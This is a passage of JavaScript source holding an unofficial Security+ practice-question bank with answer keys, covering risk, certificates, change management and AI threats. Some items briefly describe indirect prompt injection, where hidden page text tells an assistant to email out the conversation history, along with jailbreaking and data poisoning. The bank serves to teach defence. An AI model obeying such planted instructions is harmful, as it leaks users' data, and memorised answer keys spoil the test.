risk?","options":[{"id":"A","text":"$200,000","correct":false},{"id":"B","text":"$40,000","correct":false},{"id":"C","text":"$20,000","correct":true},{"id":"D","text":"$2,000","correct":false}],"explanation":"SLE = asset value x EF = $400,000 x 0.5 = $200,000. ALE = SLE x ARO = $200,000 x 0.1 = $20,000.","reference":"Objective 5.2 - Risk analysis: SLE, ARO, ALE"},{"id":"ex027","type":"mcq-single","domain":"5.0","obj":"5.2","evidence":{"type":"table","title":"Risk treatment options","columns":["Risk","ALE","Control","Annual control cost"],"rows":[["Kiosk theft","$12,000","Armoured enclosures at every site","$50,000"]]},"stem":"Based only on the figures, which decision is MOST appropriate?","options":[{"id":"A","text":"Buy the enclosures because any reduction in risk is worthwhile","correct":false},{"id":"B","text":"Avoid the risk by shutting the kiosks down permanently","correct":false},{"id":"C","text":"Transfer the risk by moving the kiosks to a partner company","correct":false},{"id":"D","text":"Accept the risk, because the control costs more than the expected annual loss","correct":true}],"explanation":"Spending $50,000 a year to reduce a $12,000 annual loss is not cost-effective, so documented acceptance (or a cheaper control) is appropriate. Avoidance and transfer are possible but not justified by the numbers alone.","reference":"Objective 5.2 - Risk management strategies"},{"id":"ex028","type":"mcq-single","domain":"5.0","obj":"5.6","evidence":{"type":"table","title":"Phishing simulation results","columns":["Quarter","Click rate","Report rate"],"rows":[["Q1","22%","8%"],["Q2","17%","15%"],["Q3","12%","24%"],["Q4","9%","35%"]]},"stem":"Which trend BEST shows that staff are now actively helping security?","options":[{"id":"A","text":"The falling click rate","correct":false},{"id":"B","text":"The rising report rate","correct":true},{"id":"C","text":"The number of quarters measured","correct":false},{"id":"D","text":"The difference between Q1 and Q4 clicks","correct":false}],"explanation":"Fewer clicks shows less risky behaviour, but a rising report rate shows staff actively escalating suspicious mail, which is what a reporting culture means. Both are useful; the report rate answers this question.","reference":"Objective 5.6 - Security awareness: reporting and monitoring"},{"id":"ex029","type":"mcq-single","domain":"1.0","obj":"1.4","evidence":{"type":"text","title":"Certificate presented by www.example.com (checked 10 June 2026)","lines":["Subject: CN=www.example.com","Subject Alternative Names: www.example.com, example.com","Issuer: Example Issuing CA 2 (chains to a trusted root)","Valid from: 01 March 2025","Valid to: 01 March 2026"]},"stem":"Browsers show a warning for this site. What is the cause?","options":[{"id":"A","text":"The certificate has expired","correct":true},{"id":"B","text":"The hostname is missing from the certificate","correct":false},{"id":"C","text":"The issuer is not trusted","correct":false},{"id":"D","text":"The certificate is self-signed","correct":false}],"explanation":"The certificate stopped being valid on 01 March 2026, before the check date. The name is listed in the SAN and the issuer chains to a trusted root. Renew, and automate renewal to prevent this.","reference":"Objective 1.4 - Certificates"},{"id":"ex030","type":"mcq-single","domain":"1.0","obj":"1.3","evidence":{"type":"table","title":"Change request CR-1182","columns":["Field","Entry"],"rows":[["Change","Upgrade core database cluster to v15"],["Impact analysis","Payments and reporting offline up to 40 minutes"],["Test results","Passed in staging"],["Maintenance window","Sunday 02:00-04:00"],["Backout plan","N/A"]]},"stem":"What should the change board require before approving CR-1182?","options":[{"id":"A","text":"A larger maintenance window","correct":false},{"id":"B","text":"A new impact analysis","correct":false},{"id":"C","text":"A documented backout plan","correct":true},{"id":"D","text":"A second round of staging tests","correct":false}],"explanation":"Without a backout plan the team has no agreed way to return to the previous version if the upgrade fails during the window. The other fields are complete.","reference":"Objective 1.3 - Change management"}];
const SEED_QUESTIONS = [...SEED_V1, ...BULK_MCQS, ...DOMAIN_EXPANSION_MCQ, ...EXHIBIT_MCQ];

// ============================================================
// SY0-801 (V8) EXPERIMENTAL PREVIEW BANK
// Built from CompTIA's published SY0-801 V8 exam objectives
// (document version 2.0, linked from comptia.org -> Security+ V8).
// Unofficial study material: not affiliated with or endorsed by CompTIA.
// ============================================================
const SY801_DOMAINS={"1.0": "General Security Concepts", "2.0": "Threats, Vulnerabilities, and Attacks", "3.0": "Security Architecture", "4.0": "Security Operations", "5.0": "Security Program Management and Oversight"};
const SY801_WEIGHTS={"1.0": 16, "2.0": 24, "3.0": 19, "4.0": 27, "5.0": 14};
const SY801_CHANGES=[
 "New objective 2.6 on AI threats and vulnerabilities: model manipulation, poisoning, prompt injection, data loss, bias, explainability, hallucinations, jailbreaking, evasion, privacy, ethics, session hijacking, code execution.",
 "Large language models added to the attack-surface list in 2.4, next to public repositories, public object storage and shadow IT.",
 "New vectors and indicators: RCS messaging, quishing (QR codes), deepfakes, session tokens, browser extensions, living-off-the-land tools, MFA bypass, impossible travel, concurrent sessions.",
 "Incident response (4.7) gains investigation as a phase and adds negotiation inside containment, plus notification, mandatory external reporting and post-incident reporting (PIR).",
 "Automation (4.6) adds agentic AI, chatbots, predictive analysis and AI-augmented baselines, with guardrails as a consideration.",
 "Operations pick up CSPM and IPAM (4.3), secrets scanning and canary accounts (4.1), passkeys and passwordless (4.5), BIMI (4.1) and SCAP (4.4).",
 "Audits and assessments (5.5) now name MITRE ATT&CK, the Cyber Kill Chain and the Diamond Model, plus known/unknown/partially known environments.",
 "Governance artifacts (5.1) are regrouped as guidelines, standards, procedures and policies, including RFCs as encryption standards.",
 "Objectives renumbered: IAM 4.6 to 4.5, automation 4.7 to 4.6, incident response 4.8 to 4.7, investigation 4.9 to 4.8.",
 "Weights move from 12/22/18/28/20 to 16/24/19/27/14 and the objective count drops from 28 to 27, so Governance loses six points while Domain 1 gains four."
];
const SY801_OBJECTIVES={
 "1.1": "Explain security concepts and controls",
 "1.2": "Given a scenario, demonstrate the impact of change management processes on security",
 "1.3": "Explain the importance of using appropriate cryptographic solutions",
 "2.1": "Explain characteristics of threats and vulnerabilities",
 "2.2": "Describe common threat actors and motivations",
 "2.3": "Describe threat vectors and sources",
 "2.4": "Explain types of vulnerabilities and attack surfaces",
 "2.5": "Given a scenario, analyze indicators of malicious activity",
 "2.6": "Summarize threats and vulnerabilities associated with AI usage",
 "3.1": "Compare and contrast security implications of different architecture models",
 "3.2": "Given a scenario, manage the security architecture to best protect the infrastructure",
 "3.3": "Summarize concepts and strategies used to protect data",
 "3.4": "Explain the importance of resilience and recovery in security architecture",
 "4.1": "Given a scenario, apply mitigating controls, techniques and solutions to secure the environment",
 "4.2": "Explain the security implications of proper hardware, software and data asset management",
 "4.3": "Given a scenario, perform tasks associated with vulnerability management",
 "4.4": "Explain security alerting and monitoring concepts and tools",
 "4.5": "Given a scenario, apply concepts related to identity and access management",
 "4.6": "Given a scenario, apply automation and orchestration solutions to secure operations",
 "4.7": "Summarize concepts associated with incident response activities",
 "4.8": "Given a scenario, use data, artifacts and sources to support a security investigation",
 "5.1": "Explain the importance of governance, risk and compliance artifacts",
 "5.2": "Explain the impact of risk management processes on the security of the organization",
 "5.3": "Explain the assessment and management processes associated with third-party risk",
 "5.4": "Summarize elements of effective security compliance",
 "5.5": "Explain concepts associated with audit and assessment activities",
 "5.6": "Given a scenario, apply security awareness concepts to improve organizational security"
};
const SY801_MCQS=[{"id":"e001","type":"mcq-single","exam":"801","domain":"1.0","obj":"1.1","stem":"Badge checks at every entrance to a data centre are which control category?","options":[{"id":"A","text":"Technical/logical","correct":false},{"id":"B","text":"Managerial/administrative","correct":false},{"id":"C","text":"Physical/environmental","correct":true},{"id":"D","text":"Operational","correct":false}],"explanation":"Badge checks are physical/environmental controls: they act on physical access to a facility. Technical/logical controls act through systems, managerial controls through process, and operational controls through day-to-day people-driven activity.","reference":"SY0-801 objective 1.1 - Explain security concepts and controls"},{"id":"e002","type":"mcq-single","exam":"801","domain":"1.0","obj":"1.1","stem":"A data centre installs bright lighting, warning signage and visible cameras primarily to discourage intruders. Which control type is this?","options":[{"id":"A","text":"Preventive","correct":false},{"id":"B","text":"Deterring","correct":true},{"id":"C","text":"Detective","correct":false},{"id":"D","text":"Corrective","correct":false}],"explanation":"Deterring controls discourage an attacker from attempting an action in the first place. The camera also detects and the light also prevents, but the stated purpose - discouraging the attempt - makes it deterring.","reference":"SY0-801 objective 1.1 - Explain security concepts and controls"},{"id":"e003","type":"mcq-single","exam":"801","domain":"1.0","obj":"1.1","stem":"A hospital runs a legacy MRI workstation on an unsupported OS that cannot be patched. The vendor places an inline intrusion prevention system in front of it. Which control type best describes the IPS in this role?","options":[{"id":"A","text":"Preventive","correct":false},{"id":"B","text":"Compensating","correct":true},{"id":"C","text":"Corrective","correct":false},{"id":"D","text":"Directive","correct":false}],"explanation":"The primary control (patching) is not possible, so an alternative control is substituted. That is the definition of a compensating control. The IPS is also preventive in mechanism, but its classification here comes from standing in for an unavailable control.","reference":"SY0-801 objective 1.1 - Explain security concepts and controls"},{"id":"e004","type":"mcq-single","exam":"801","domain":"1.0","obj":"1.1","stem":"A contract PDF must prove the sender approved it and that nobody altered it afterwards. Which solution satisfies BOTH requirements?","options":[{"id":"A","text":"Encrypt the PDF with the receiver's public key","correct":false},{"id":"B","text":"Hash the PDF and store the hash on the sender's laptop","correct":false},{"id":"C","text":"A digital signature created with the sender's private key and verified with the sender's public key","correct":true},{"id":"D","text":"AES-256 encryption of the PDF at rest","correct":false}],"explanation":"A digital signature is generated with the sender's private key and verified with the sender's public key. Verification proves origin (non-repudiation) and any change to the file invalidates the signature (integrity). Hashing alone proves nothing about who produced the hash, and encryption alone provides confidentiality, not proof of origin.","reference":"SY0-801 objective 1.1 - Explain security concepts and controls"},{"id":"e005","type":"mcq-single","exam":"801","domain":"1.0","obj":"1.2","stem":"A payment API starts failing immediately after a change is deployed. Rather than restore the backup, the team ships a corrective hotfix inside the same maintenance window and monitors it. What is this practice called?","options":[{"id":"A","text":"Backout planning","correct":false},{"id":"B","text":"Fail forward","correct":true},{"id":"C","text":"Impact analysis","correct":false},{"id":"D","text":"Standard operating procedure","correct":false}],"explanation":"Fail forward means fixing the failed change in place instead of rolling back, usually because rolling back is riskier or slower. A backout plan is the documented rollback path, which the team deliberately did not use.","reference":"SY0-801 objective 1.2 - Given a scenario, demonstrate the impact of change management processes on security"},{"id":"e006","type":"mcq-single","exam":"801","domain":"1.0","obj":"1.2","stem":"During a maintenance window a service restart breaks a legacy reporting job that nobody had mapped. Which change management element was missing?","options":[{"id":"A","text":"Version control","correct":false},{"id":"B","text":"Dependencies","correct":true},{"id":"C","text":"Backout planning","correct":false},{"id":"D","text":"Test results","correct":false}],"explanation":"Dependencies are the upstream and downstream systems a change can affect. Service restarts are explicitly called out as a technical implication in objective 1.2 precisely because unmapped dependencies surface as outages.","reference":"SY0-801 objective 1.2 - Given a scenario, demonstrate the impact of change management processes on security"},{"id":"e007","type":"mcq-single","exam":"801","domain":"1.0","obj":"1.2","stem":"Which document provides repeatable, step-by-step instructions for performing a routine technical task?","options":[{"id":"A","text":"Policy","correct":false},{"id":"B","text":"Standard","correct":false},{"id":"C","text":"Standard operating procedure","correct":true},{"id":"D","text":"Guideline","correct":false}],"explanation":"An SOP is the detailed, repeatable procedure. A policy states intent and is mandatory; a standard defines a required specification such as password length; a guideline is recommended rather than mandatory.","reference":"SY0-801 objective 1.2 - Given a scenario, demonstrate the impact of change management processes on security"},{"id":"e008","type":"mcq-single","exam":"801","domain":"1.0","obj":"1.3","stem":"A payroll table stores salaries in a single column. Database administrators must not read salaries, but the application must still query rows and enforce referential integrity. Which encryption level fits BEST?","options":[{"id":"A","text":"Full-disk encryption","correct":false},{"id":"B","text":"Volume encryption","correct":false},{"id":"C","text":"Record-level encryption of the salary values","correct":true},{"id":"D","text":"File-level encryption of the database file","correct":false}],"explanation":"Record-level (field/column) encryption protects specific values while leaving the surrounding rows readable and joinable, which keeps referential integrity intact. Full-disk, volume and file encryption all leave the data readable to anyone who can query the running database.","reference":"SY0-801 objective 1.3 - Explain the importance of using appropriate cryptographic solutions"},{"id":"e009","type":"mcq-single","exam":"801","domain":"1.0","obj":"1.3","stem":"An organisation must be able to recover encrypted archives if the only administrator who knows the passphrase leaves. Which PKI concept addresses this?","options":[{"id":"A","text":"Key escrow","correct":true},{"id":"B","text":"Key stretching","correct":false},{"id":"C","text":"Certificate signing request","correct":false},{"id":"D","text":"Wildcard certificate","correct":false}],"explanation":"Key escrow stores a copy of a key with a trusted third party so it can be recovered under defined circumstances. Key stretching hardens weak passwords; a CSR is part of certificate enrolment.","reference":"SY0-801 objective 1.3 - Explain the importance of using appropriate cryptographic solutions"},{"id":"e010","type":"mcq-multi","exam":"801","domain":"1.0","obj":"1.3","stem":"Which TWO mechanisms can report whether a certificate has been revoked?","options":[{"id":"A","text":"Certificate revocation list (CRL)","correct":true},{"id":"B","text":"Online Certificate Status Protocol (OCSP)","correct":true},{"id":"C","text":"Certificate signing request (CSR)","correct":false},{"id":"D","text":"Subject alternative name (SAN)","correct":false},{"id":"E","text":"Key derivation function (KDF)","correct":false}],"explanation":"CRLs are signed lists of revoked serial numbers; OCSP returns the status of one certificate. OCSP stapling reduces the client-side cost of checking. CSR, SAN and KDF play no part in revocation status.","reference":"SY0-801 objective 1.3 - Explain the importance of using appropriate cryptographic solutions","selectCount":2},{"id":"e011","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.1","stem":"A vulnerability scan returns two findings. One is CVSS 9.8 on an isolated lab host for which no exploit exists. The other is CVSS 7.5 on an internet-facing load balancer that is being exploited in the wild. Which should be prioritised first?","options":[{"id":"A","text":"The 9.8 finding, because CVSS is the primary ranking","correct":false},{"id":"B","text":"The 7.5 finding, because it is exposed and actively exploited","correct":true},{"id":"C","text":"Both at the same time, because either could be a breach","correct":false},{"id":"D","text":"Neither until the vendor publishes a patch","correct":false}],"explanation":"Objective 2.1 pairs scoring with likelihood, impact and prioritisation. CVSS measures severity, not exposure or exploitation. An actively exploited internet-facing service outranks a higher score on an isolated host that nobody can reach.","reference":"SY0-801 objective 2.1 - Explain characteristics of threats and vulnerabilities"},{"id":"e012","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.2","stem":"Which threat actor is MOST likely to conduct long-term espionage with sustained funding and advanced capability?","options":[{"id":"A","text":"Hacktivist","correct":false},{"id":"B","text":"State-sponsored actor","correct":true},{"id":"C","text":"Unskilled attacker","correct":false},{"id":"D","text":"Accidental insider","correct":false}],"explanation":"State-sponsored actors combine funding, patience and sophistication, and their usual motivation is espionage or political influence rather than notoriety or financial gain.","reference":"SY0-801 objective 2.2 - Describe common threat actors and motivations"},{"id":"e013","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.2","stem":"An employee emails a customer list to a personal address so they can work from home over the weekend. They gain nothing from it and there is no malicious intent. Which actor category is this?","options":[{"id":"A","text":"Malicious insider","correct":false},{"id":"B","text":"Accidental/unintentional insider","correct":true},{"id":"C","text":"Competitor","correct":false},{"id":"D","text":"Organised crime","correct":false}],"explanation":"Objective 2.2 separates malicious insiders from accidental ones. Convenience-driven policy violation with no intent is an accidental/unintentional insider event, and the control response is training and monitoring rather than disciplinary action.","reference":"SY0-801 objective 2.2 - Describe common threat actors and motivations"},{"id":"e014","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.3","stem":"Attackers start using a carrier messaging standard that supports rich media, read receipts and verified business profiles, because the organisation only filters plain SMS links. Which vector does this describe?","options":[{"id":"A","text":"Rich Communication Services (RCS)","correct":true},{"id":"B","text":"Near-field communication (NFC)","correct":false},{"id":"C","text":"Virtual Network Computing (VNC)","correct":false},{"id":"D","text":"Simple Mail Transfer Protocol (SMTP)","correct":false}],"explanation":"RCS is the newer carrier messaging standard and is explicitly listed as a message-based vector in objective 2.3. NFC is a short-range physical proximity signal; VNC is remote desktop; SMTP is email.","reference":"SY0-801 objective 2.3 - Describe threat vectors and sources"},{"id":"e015","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.3","stem":"A malicious browser extension reads the authentication cookie right after login and replays it from another country. Which vector and artifact does this illustrate?","options":[{"id":"A","text":"Browser-based vector using a stolen session token","correct":true},{"id":"B","text":"Network-based vector using a session key","correct":false},{"id":"C","text":"Endpoint-based vector using a keylogger","correct":false},{"id":"D","text":"Supply chain-based vector using a poisoned update","correct":false}],"explanation":"Browser extensions, cookies and session tokens are all listed under the browser-based vector in objective 2.3. Replaying the token lets the attacker inherit the authenticated session without knowing the password, which is why session tokens are called out separately from credentials.","reference":"SY0-801 objective 2.3 - Describe threat vectors and sources","tag":"new"},{"id":"e016","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.3","stem":"An intruder uses certutil and rundll32, already present on the host, to download and execute a payload, and never drops a distinct malware binary. Which vector is in use?","options":[{"id":"A","text":"Living-off-the-land built-in tools","correct":true},{"id":"B","text":"External media","correct":false},{"id":"C","text":"Signal-based","correct":false},{"id":"D","text":"Human-based impersonation","correct":false}],"explanation":"Living-off-the-land means abusing binaries the operating system already ships so that nothing new appears on disk. It is listed under built-in tools in objective 2.3 and often produces fileless activity that signature-based tooling misses.","reference":"SY0-801 objective 2.3 - Describe threat vectors and sources","tag":"new"},{"id":"e017","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.3","stem":"A QR code pasted over a parking meter leads users to a credential-harvesting page. What is this technique called?","options":[{"id":"A","text":"Smishing","correct":false},{"id":"B","text":"Vishing","correct":false},{"id":"C","text":"Quishing","correct":true},{"id":"D","text":"Whaling","correct":false}],"explanation":"Quishing is QR-code phishing, new to the V8 social engineering list in objective 2.5. Smishing is SMS, vishing is voice, and whaling targets executives specifically.","reference":"SY0-801 objective 2.3 - Describe threat vectors and sources","tag":"new"},{"id":"e018","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.4","stem":"An application checks a file's permissions, and the file is replaced with a different one before the application opens it. Which vulnerability class is this?","options":[{"id":"A","text":"Race condition (time-of-check to time-of-use)","correct":true},{"id":"B","text":"Buffer overflow","correct":false},{"id":"C","text":"Directory traversal","correct":false},{"id":"D","text":"Replay attack","correct":false}],"explanation":"The window between the permission check (time-of-check) and the use (time-of-use) is the classic TOCTOU race condition, listed under application vulnerabilities in objective 2.4.","reference":"SY0-801 objective 2.4 - Explain types of vulnerabilities and attack surfaces"},{"id":"e019","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.4","stem":"A developer commits an API key to a public Git repository while debugging. Which attack surface does objective 2.4 use to describe this?","options":[{"id":"A","text":"Hardcoded secrets in public repositories","correct":true},{"id":"B","text":"Unpatched systems","correct":false},{"id":"C","text":"Rogue devices","correct":false},{"id":"D","text":"Public object storage","correct":false}],"explanation":"Objective 2.4 lists code-level weaknesses (hardcoded secrets, unsafe exception handling) and public repositories as separate attack surfaces. Secrets scanning in objective 4.1 exists specifically to catch this before commit.","reference":"SY0-801 objective 2.4 - Explain types of vulnerabilities and attack surfaces"},{"id":"e020","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.4","stem":"Which technology is named as an attack surface in SY0-801 but was not listed in SY0-701?","options":[{"id":"A","text":"Large language models","correct":true},{"id":"B","text":"VPN concentrators","correct":false},{"id":"C","text":"USB hubs","correct":false},{"id":"D","text":"Print servers","correct":false}],"explanation":"Large language models join the attack surface list in objective 2.4 alongside misconfiguration, shadow IT and public object storage. The separate AI risk objective (2.6) then covers what can go wrong when they are used.","reference":"SY0-801 objective 2.4 - Explain types of vulnerabilities and attack surfaces","tag":"new"},{"id":"e021","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.5","stem":"A user authenticates from Nairobi and, twenty minutes later, from Frankfurt. Both sessions remain active and MFA was satisfied only once. Which pair of indicators is present?","options":[{"id":"A","text":"Impossible travel and concurrent sessions","correct":true},{"id":"B","text":"Account lockout and password spraying","correct":false},{"id":"C","text":"Log manipulation and time skew","correct":false},{"id":"D","text":"Excessive resource consumption and fileless malware","correct":false}],"explanation":"Impossible travel and concurrent sessions are both named indicators in objective 2.5. Together with a single MFA satisfaction they suggest the session token was stolen rather than the password guessed.","reference":"SY0-801 objective 2.5 - Given a scenario, analyze indicators of malicious activity"},{"id":"e022","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.5","stem":"After gaining access, an attacker deletes authentication entries from the audit log. Which indicator of compromise does this represent?","options":[{"id":"A","text":"Log manipulation","correct":true},{"id":"B","text":"Plaintext strings","correct":false},{"id":"C","text":"Account lockout","correct":false},{"id":"D","text":"Excessive resource consumption","correct":false}],"explanation":"Log manipulation is an explicit indicator in objective 2.5. Defences include shipping logs off-host immediately, file/log integrity monitoring (objective 4.8) and write-once storage.","reference":"SY0-801 objective 2.5 - Given a scenario, analyze indicators of malicious activity"},{"id":"e023","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.6","stem":"An assistant summarises web pages on request. One page contains hidden text instructing the assistant to email the conversation history to an external address. Which AI threat is this?","options":[{"id":"A","text":"Indirect prompt injection","correct":true},{"id":"B","text":"Data poisoning","correct":false},{"id":"C","text":"Model manipulation","correct":false},{"id":"D","text":"Hallucination","correct":false}],"explanation":"Indirect prompt injection hides instructions in content the model later ingests, rather than in the user's own prompt. Data poisoning and model manipulation change the model or its training data; hallucination is fabricated output.","reference":"SY0-801 objective 2.6 - Summarize threats and vulnerabilities associated with AI usage","tag":"new"},{"id":"e024","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.6","stem":"An attacker contributes thousands of subtly biased documents to the corpus used to train a support model, so it later misclassifies similar inputs. Which AI threat is this?","options":[{"id":"A","text":"Model manipulation","correct":false},{"id":"B","text":"Data poisoning","correct":true},{"id":"C","text":"Jailbreaking","correct":false},{"id":"D","text":"Evasion","correct":false}],"explanation":"Poisoning tampers with the data used to train or fine-tune a model. Model manipulation covers tampering with the model itself; jailbreaking and evasion operate on prompts and inputs at run time.","reference":"SY0-801 objective 2.6 - Summarize threats and vulnerabilities associated with AI usage","tag":"new"},{"id":"e025","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.6","stem":"A model denies a loan application and the bank cannot explain which factors produced the decision when the regulator asks. Which AI concern does this raise?","options":[{"id":"A","text":"Explainability","correct":true},{"id":"B","text":"Hallucination","correct":false},{"id":"C","text":"Bias","correct":false},{"id":"D","text":"Data loss","correct":false}],"explanation":"Explainability is the ability to account for how a model reached an output. Bias is skewed outcomes, hallucination is invented content, and data loss is disclosure or destruction of data.","reference":"SY0-801 objective 2.6 - Summarize threats and vulnerabilities associated with AI usage","tag":"new"},{"id":"e026","type":"mcq-multi","exam":"801","domain":"2.0","obj":"2.6","stem":"Which TWO AI threats involve tampering with the model itself or with the data used to train or tune it?","options":[{"id":"A","text":"Model manipulation","correct":true},{"id":"B","text":"Poisoning","correct":true},{"id":"C","text":"Jailbreaking","correct":false},{"id":"D","text":"Hallucination","correct":false},{"id":"E","text":"Evasion","correct":false}],"explanation":"Model manipulation and poisoning alter the model or the data behind it and persist across users. Jailbreaking and evasion are input-level techniques, and hallucination is an output-quality issue.","reference":"SY0-801 objective 2.6 - Summarize threats and vulnerabilities associated with AI usage","selectCount":2,"tag":"new"},{"id":"e027","type":"mcq-single","exam":"801","domain":"2.0","obj":"2.6","stem":"A user composes a chain of prompts specifically to bypass a chatbot's safety guardrails and make it produce restricted content. Which AI threat is this?","options":[{"id":"A","text":"Jailbreaking","correct":true},{"id":"B","text":"Evasion","correct":false},{"id":"C","text":"Session hijacking","correct":false},{"id":"D","text":"Code execution","correct":false}],"explanation":"Jailbreaking is deliberate circumvention of model guardrails. Evasion aims to avoid detection or classification, session hijacking steals an authenticated AI session, and code execution abuses the model or its tooling to run commands.","reference":"SY0-801 objective 2.6 - Summarize threats and vulnerabilities associated with AI usage","tag":"new"},{"id":"e028","type":"mcq-single","exam":"801","domain":"3.0","obj":"3.1","stem":"A team migrates an application to serverless functions. Who is responsible for patching the runtime operating system that executes the functions?","options":[{"id":"A","text":"The cloud provider","correct":true},{"id":"B","text":"The application team","correct":false},{"id":"C","text":"The customer, because functions run on customer hosts","correct":false},{"id":"D","text":"Nobody, because serverless has no OS","correct":false}],"explanation":"In function-as-a-service the provider owns the runtime and its patching; the customer owns code, configuration, identity and data. Responsibility is an explicit technical consideration in objective 3.1.","reference":"SY0-801 objective 3.1 - Compare and contrast security implications of different architecture models"},{"id":"e029","type":"mcq-single","exam":"801","domain":"3.0","obj":"3.1","stem":"Several government agencies share a cloud environment that is restricted to those tenants and not offered to the public. Which deployment model is this?","options":[{"id":"A","text":"Public","correct":false},{"id":"B","text":"Private","correct":false},{"id":"C","text":"Community","correct":true},{"id":"D","text":"Hybrid","correct":false}],"explanation":"A community cloud is shared by organisations with common requirements and is not open to the general public. Objective 3.1 lists hybrid, private, public and community deployment models.","reference":"SY0-801 objective 3.1 - Compare and contrast security implications of different architecture models"},{"id":"e030","type":"mcq-single","exam":"801","domain":"3.0","obj":"3.1","stem":"A multinational runs workloads in several clouds but must keep EU customer records inside the EU. Which business consideration drives the placement decision?","options":[{"id":"A","text":"Data sovereignty","correct":true},{"id":"B","text":"Scalability","correct":false},{"id":"C","text":"Usability","correct":false},{"id":"D","text":"Ease of recovery","correct":false}],"explanation":"Data sovereignty is the legal and regulatory constraint on where data may reside. Data classification may drive handling requirements, but the geographic restriction itself is sovereignty.","reference":"SY0-801 objective 3.1 - Compare and contrast security implications of different architecture models"},{"id":"e031","type":"mcq-single","exam":"801","domain":"3.0","obj":"3.2","stem":"Public web servers must be reachable from the internet, application servers must accept traffic only from the web tier, and the database must accept traffic only from the application tier. Which design meets this?","options":[{"id":"A","text":"One flat subnet with host firewalls on each server","correct":false},{"id":"B","text":"Separate security zones with device placement enforced by segmentation and access control","correct":true},{"id":"C","text":"A single VLAN with 802.1X on every port","correct":false},{"id":"D","text":"Putting the database in the same zone as the web servers and relying on strong passwords","correct":false}],"explanation":"Objective 3.2 covers device placement, security zones and segmentation. Distinct zones with least-privilege rules between them are what actually enforce the tiering; a shared subnet still permits lateral traffic if a host is compromised.","reference":"SY0-801 objective 3.2 - Given a scenario, manage the security architecture to best protect the infrastructure"},{"id":"e032","type":"mcq-single","exam":"801","domain":"3.0","obj":"3.2","stem":"An administrator accumulates permissions from three successive roles over two years until they can approve, deploy and audit their own changes. Which concept describes this?","options":[{"id":"A","text":"Privilege creep","correct":true},{"id":"B","text":"Least privilege","correct":false},{"id":"C","text":"Separation of duties","correct":false},{"id":"D","text":"Role-based access control","correct":false}],"explanation":"Privilege creep is the gradual accumulation of rights that no longer match the current role. It is an explicit objective 3.2 term, and periodic access review is the control that catches it.","reference":"SY0-801 objective 3.2 - Given a scenario, manage the security architecture to best protect the infrastructure"},{"id":"e033","type":"mcq-single","exam":"801","domain":"3.0","obj":"3.2","stem":"Management interfaces must not share the production data path and must remain reachable when the production network is down. Which control satisfies this?","options":[{"id":"A","text":"Out-of-band management","correct":true},{"id":"B","text":"A jump host on the production VLAN","correct":false},{"id":"C","text":"A VPN concentrator in the DMZ","correct":false},{"id":"D","text":"A read-only service account","correct":false}],"explanation":"Out-of-band management uses a separate, dedicated path - often a management VLAN or separate console network - so administrative access survives a production outage and cannot be reached from the data plane.","reference":"SY0-801 objective 3.2 - Given a scenario, manage the security architecture to best protect the infrastructure"},{"id":"e034","type":"mcq-single","exam":"801","domain":"3.0","obj":"3.3","stem":"Card numbers must be replaced with reversible non-sensitive values of the same length that preserve referential integrity in downstream joins. Which technique is this?","options":[{"id":"A","text":"Tokenization","correct":true},{"id":"B","text":"Data masking","correct":false},{"id":"C","text":"Hashing","correct":false},{"id":"D","text":"Deidentification","correct":false}],"explanation":"Tokenization substitutes a token for the sensitive value and keeps a mapping so it can be reversed by authorised systems. Masking permanently obscures characters, hashing is one-way, and deidentification removes association with an identity.","reference":"SY0-801 objective 3.3 - Summarize concepts and strategies used to protect data"},{"id":"e035","type":"mcq-single","exam":"801","domain":"3.0","obj":"3.3","stem":"A hospital sends patient records to a SaaS billing vendor for processing and remains responsible for how the data is used. Which role does the vendor hold?","options":[{"id":"A","text":"Data controller","correct":false},{"id":"B","text":"Data processor","correct":true},{"id":"C","text":"Data owner","correct":false},{"id":"D","text":"Data steward","correct":false}],"explanation":"The hospital determines purpose and means and is the controller; the vendor processes on the controller's behalf and is the processor. Objective 3.3 lists owner, custodian, steward, operator, controller and subprocessor as distinct roles.","reference":"SY0-801 objective 3.3 - Summarize concepts and strategies used to protect data"},{"id":"e036","type":"mcq-single","exam":"801","domain":"3.0","obj":"3.3","stem":"Restricting access to records based on the physical location from which the request originates is called:","options":[{"id":"A","text":"Geofencing","correct":true},{"id":"B","text":"Data placement","correct":false},{"id":"C","text":"Marking and labelling","correct":false},{"id":"D","text":"Data retention","correct":false}],"explanation":"Geofencing applies location-based restrictions to data access. Data placement is where data is stored; marking and labelling is classification metadata on the data itself.","reference":"SY0-801 objective 3.3 - Summarize concepts and strategies used to protect data"},{"id":"e037","type":"mcq-single","exam":"801","domain":"3.0","obj":"3.4","stem":"A service has an RPO of 15 minutes and an RTO of 4 hours. Which statement is correct?","options":[{"id":"A","text":"Up to 15 minutes of data may be lost and service must be restored within 4 hours","correct":true},{"id":"B","text":"Service must be restored within 15 minutes and no data may be lost","correct":false},{"id":"C","text":"Up to 4 hours of data may be lost and service must be restored within 15 minutes","correct":false},{"id":"D","text":"Backups must complete within 15 minutes of the outage","correct":false}],"explanation":"RPO bounds acceptable data loss measured backwards from the incident; RTO bounds acceptable downtime measured forwards to restored service. They are independent and are both listed under recovery metrics in objective 3.4.","reference":"SY0-801 objective 3.4 - Explain the importance of resilience and recovery in security architecture"},{"id":"e038","type":"mcq-single","exam":"801","domain":"3.0","obj":"3.4","stem":"Which site type has no pre-installed hardware and therefore the longest recovery time?","options":[{"id":"A","text":"Hot site","correct":false},{"id":"B","text":"Warm site","correct":false},{"id":"C","text":"Cold site","correct":true},{"id":"D","text":"Mobile site","correct":false}],"explanation":"A cold site provides space and utilities only. Warm sites have some infrastructure, and hot sites are ready to take over immediately - which is why they cost the most.","reference":"SY0-801 objective 3.4 - Explain the importance of resilience and recovery in security architecture"},{"id":"e039","type":"mcq-single","exam":"801","domain":"4.0","obj":"4.1","stem":"A decoy administrative account has no legitimate use; any authentication attempt triggers a high-priority alert. What is this 